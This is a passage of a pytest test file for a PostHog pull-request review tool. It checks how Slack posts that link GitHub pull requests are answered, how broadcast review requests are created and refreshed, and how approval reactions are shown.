        status=ReviewRunStatus.COMPLETED, verdict=ReviewVerdict.APPROVED, verdict_posted_at=VERDICT_POSTED_AT
    )
    recorder.pr_reviews[(REPO, 190)] = [
        {"user": {"login": "stamphog[bot]", "type": "Bot"}, "state": "APPROVED", "commit_id": "sha190b"}
    ]
    with override_settings(STAMPHOG_GITHUB_APP_SLUG="stamphog"):
        assert _refresh(request).status == BroadcastRequestStatus.STAMPHOG_APPROVED
    assert fakes.FakeSlackIntegration.updated_messages[-1]["ts"] == card["ts"]
    assert _reactions(card["ts"]) == _reactions(LINK_TS) == {"eyes", "white_check_mark"}
    assert len(_link_cards()) == 1


@pytest.mark.parametrize(
    "case, expect_handled",
    [
        pytest.param("another_channel", False, id="not_a_broadcast_channel"),
        pytest.param("no_link", False, id="no_pull_request_link"),
        pytest.param("another_repository", False, id="repository_without_broadcast"),
        pytest.param("broadcast_off", False, id="broadcast_turned_off"),
        pytest.param("excluded_from_project", False, id="repository_out_of_the_project_channel"),
        # The post is a request for people either way, so the agent does not answer it, but nobody hears why.
        pytest.param("outsider", True, id="poster_outside_the_project"),
        pytest.param("unresolved", True, id="poster_without_a_posthog_account"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_pull_request_link_that_nobody_may_ask_about_stays_silent(
    team, user, stamphog_chain: StamphogChain, case: str, expect_handled: bool
) -> None:
    repo_config = _link_channel(team.id, via_project=case == "excluded_from_project")
    if case in ("broadcast_off", "excluded_from_project"):
        repo_config.broadcast_enabled = False
        repo_config.save()
    stamphog_chain.recorder.register_pr(REPO, 191, _silent_review_pr(191, "sha191a"), _pr_files())
    outsider = User.objects.create(email="outsider@example.com", distinct_id="outsider-191")
    user_ids = {"outsider": (outsider.id,), "unresolved": ()}.get(case, (user.id,))
    repository = "acme/gadgets" if case == "another_repository" else REPO
    text = "Can someone look?" if case == "no_link" else f"<https://github.com/{repository}/pull/191>"

    handled = _post_link(text, user_ids=user_ids, channel="C0OTHER" if case == "another_channel" else BROADCAST_CHANNEL)

    assert handled is expect_handled
    assert not BroadcastRequest.objects.for_team(team.id).exists()
    assert fakes.FakeSlackIntegration.posted_messages == []


@pytest.mark.parametrize(
    "case, expect_reply",
    [
        pytest.param(
            "card_posted",
            "Already asked here: <" + fakes.slack_permalink(BROADCAST_CHANNEL, "1700000000.000100") + ">",
            id="active_request_with_a_card",
        ),
        pytest.param(
            "waiting_for_stamphog",
            "Someone already asked for reviews on this pull request.",
            id="active_request_without_a_card",
        ),
        pytest.param("stamphog_approved", "This pull request is already auto-approved.", id="stamphog_approved"),
        # A maintainer dismissed the approval on GitHub, which the product DB does not see.
        pytest.param("stamphog_approval_dismissed", None, id="stamphog_approval_dismissed"),
        pytest.param("person_approved", "Already approved by maintainer.", id="person_approved"),
        # A silent review withheld its refusal, so the card goes out and shows nothing of it.
        pytest.param("withheld_refusal", None, id="withheld_silent_refusal"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_pull_request_link_answers_in_its_thread_instead_of_a_second_card(
    team, user, stamphog_chain: StamphogChain, case: str, expect_reply: str | None
) -> None:
    repo_config = _link_channel(team.id)
    stamphog_chain.recorder.register_pr(REPO, 192, _silent_review_pr(192, "sha192a"), _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=192, author_login="devex-dev"
    )
    if case == "person_approved":
        stamphog_chain.recorder.pr_reviews[(REPO, 192)] = [
            {
                "user": {"login": "maintainer", "type": "User"},
                "author_association": "MEMBER",
                "state": "APPROVED",
                "commit_id": "sha192a",
            }
        ]
    elif case in ("card_posted", "waiting_for_stamphog"):
        posted = case == "card_posted"
        request = BroadcastRequest.objects.for_team(team.id).create(
            team_id=team.id,
            pull_request=pull_request,
            status=BroadcastRequestStatus.OPEN if posted else BroadcastRequestStatus.PENDING,
            head_sha="sha192a",
            requested_via=BroadcastRequestSource.SLACK,
        )
        if posted:
            BroadcastRequestDelivery.objects.for_team(team.id).create(
                team_id=team.id,
                broadcast_request=request,
                kind=BroadcastRequestDeliveryKind.SLACK_MESSAGE,
                state=BroadcastRequestDelivery.State.POSTED,
                channel_id=BROADCAST_CHANNEL,
                message_ts="1700000000.000100",
                permalink=fakes.slack_permalink(BROADCAST_CHANNEL, "1700000000.000100"),
                posted_at=timezone.now(),
            )
    else:
        approved = case in ("stamphog_approved", "stamphog_approval_dismissed")
        if approved:
            stamphog_chain.recorder.pr_reviews[(REPO, 192)] = [
                {
                    "user": {"login": "stamphog[bot]", "type": "Bot"},
                    "state": "DISMISSED" if case == "stamphog_approval_dismissed" else "APPROVED",
                    "commit_id": "sha192a",
                }
            ]
        ReviewRun.objects.for_team(team.id).create(
            team_id=team.id,
            pull_request=pull_request,
            head_sha="sha192a",
            status=ReviewRunStatus.COMPLETED,
            verdict=ReviewVerdict.APPROVED if approved else ReviewVerdict.REFUSED,
            verdict_posted_at=VERDICT_POSTED_AT if approved else None,
            output={} if approved else {"reviewer_raw": _refused_engine_output(), "review_trigger": "reviewhog_clean"},
        )

    with override_settings(STAMPHOG_GITHUB_APP_SLUG="stamphog"):
        assert _post_link(f"<https://github.com/{REPO}/pull/192>", user_ids=(user.id,))

    replies = _link_replies()
    if expect_reply is None:
        assert replies == []
        (card,) = _link_cards()
        assert card["thread_ts"] == LINK_TS
        assert "billing change" not in _rendered(card["blocks"])
    else:
        assert replies == [expect_reply]
        assert _link_cards() == []
        assert fakes.FakeSlackIntegration.posted_messages[0]["thread_ts"] == LINK_TS
    pull_request_reads = [path for path, _ in stamphog_chain.recorder.request_priorities if "/pulls/192" in path]
    assert (pull_request_reads == []) is (case in ("card_posted", "waiting_for_stamphog"))
    assert BroadcastRequest.objects.for_team(team.id).filter(
        requested_via=BroadcastRequestSource.SLACK_LINK
    ).exists() is (expect_reply is None)


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_every_pull_request_link_in_a_post_gets_its_own_answer(team, user, stamphog_chain: StamphogChain) -> None:
    _link_channel(team.id)
    recorder = stamphog_chain.recorder
    recorder.register_pr(REPO, 193, _silent_review_pr(193, "sha193a"), _pr_files())
    recorder.register_pr(REPO, 194, _silent_review_pr(194, "sha194a"), _pr_files())
    recorder.pr_reviews[(REPO, 194)] = [
        {
            "user": {"login": "maintainer", "type": "User"},
            "author_association": "MEMBER",
            "state": "APPROVED",
            "commit_id": "sha194a",
        }
    ]
    first = f"https://github.com/{REPO}/pull/193"
    text = f"Two for review: <{first}> and <https://github.com/{REPO}/pull/194>, and <{first}> again"

    assert _post_link(text, user_ids=(user.id,))

    (card,) = _link_cards()
    assert card["thread_ts"] == LINK_TS
    assert "pull/193" in _rendered(card["blocks"])
    assert _link_replies() == [f"{REPO}#194: Already approved by maintainer."]
    assert list(BroadcastRequest.objects.for_team(team.id).values_list("pull_request__pr_number", flat=True)) == [193]


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_post_with_several_pull_requests_shows_the_check_mark_once_every_one_is_approved(
    team, user, stamphog_chain: StamphogChain
) -> None:
    _link_channel(team.id)
    recorder = stamphog_chain.recorder
    for number in (196, 197):
        recorder.register_pr(REPO, number, _silent_review_pr(number, f"sha{number}a"), _pr_files())
    assert _post_link(
        f"Two for review: <https://github.com/{REPO}/pull/196> <https://github.com/{REPO}/pull/197>",
        user_ids=(user.id,),
    )
    first, second = (
        BroadcastRequest.objects.for_team(team.id).get(pull_request__pr_number=number) for number in (196, 197)
    )
    first_card, second_card = _link_cards()

    def _approve(number: int) -> None:
        recorder.pr_reviews[(REPO, number)] = [
            {
                "user": {"login": "maintainer", "type": "User"},
                "author_association": "MEMBER",
                "state": "APPROVED",
                "commit_id": f"sha{number}a",
            }
        ]

    BroadcastRequestParticipant.objects.for_team(team.id).create(
        team_id=team.id, broadcast_request=second, slack_user_id="U0LOOKER", display_name="Lou"
    )
    _approve(196)
    assert _refresh(first).status == BroadcastRequestStatus.APPROVED
    assert _reactions(first_card["ts"]) == {"white_check_mark"}
    assert _reactions(LINK_TS) == {"eyes"}

    _approve(197)
    assert _refresh(second).status == BroadcastRequestStatus.APPROVED
    assert _reactions(second_card["ts"]) == _reactions(LINK_TS) == {"eyes", "white_check_mark"}


@pytest.mark.parametrize(
    "installation_id, expected",
    [
        # The PostHog App's review delivery names no stamphog installation, so every project holding the pull request
        # hears about it.
        pytest.param("", {"own", "other_project"}, id="posthog_app_review"),
        pytest.param(INSTALLATION_ID, {"own"}, id="stamphog_app_pull_request"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_github_delivery_refreshes_every_active_broadcast_request_of_its_pull_request(
    team, installation_id: str, expected: set[str]
) -> None:
    other_team = Team.objects.create(organization=team.organization, name="Other project")
    other_config = _repo_config(other_team.id)
    other_config.installation_id = "3003"
    other_config.save()
    own_config = _repo_config(team.id)

    def _request(repo_config: StamphogRepoConfig, pr_number: int, status: BroadcastRequestStatus) -> tuple[int, str]:
        pull_request, _ = PullRequest.objects.for_team(repo_config.team_id).get_or_create(
            team_id=repo_config.team_id, repo_config=repo_config, pr_number=pr_number
        )
        request = BroadcastRequest.objects.for_team(repo_config.team_id).create(
            team_id=repo_config.team_id,
            pull_request=pull_request,
            status=status,
            head_sha="sha173a",
            requested_via=BroadcastRequestSource.API,
        )
        return repo_config.team_id, str(request.id)

    labels = {
        _request(own_config, 173, BroadcastRequestStatus.APPROVED): "own",
        _request(own_config, 173, BroadcastRequestStatus.MERGED): "own_final",
        _request(own_config, 174, BroadcastRequestStatus.OPEN): "own_other_pull_request",
        _request(other_config, 173, BroadcastRequestStatus.PENDING): "other_project",
    }

    with patch.object(refresh_broadcast_request, "delay") as refresh_delay:
        refresh_broadcast_requests_for_pull_request(repository=REPO, pr_number=173, installation_id=installation_id)

    queued = [labels[(c.kwargs["team_id"], c.kwargs["broadcast_request_id"])] for c in refresh_delay.call_args_list]
    assert sorted(queued) == sorted(expected)
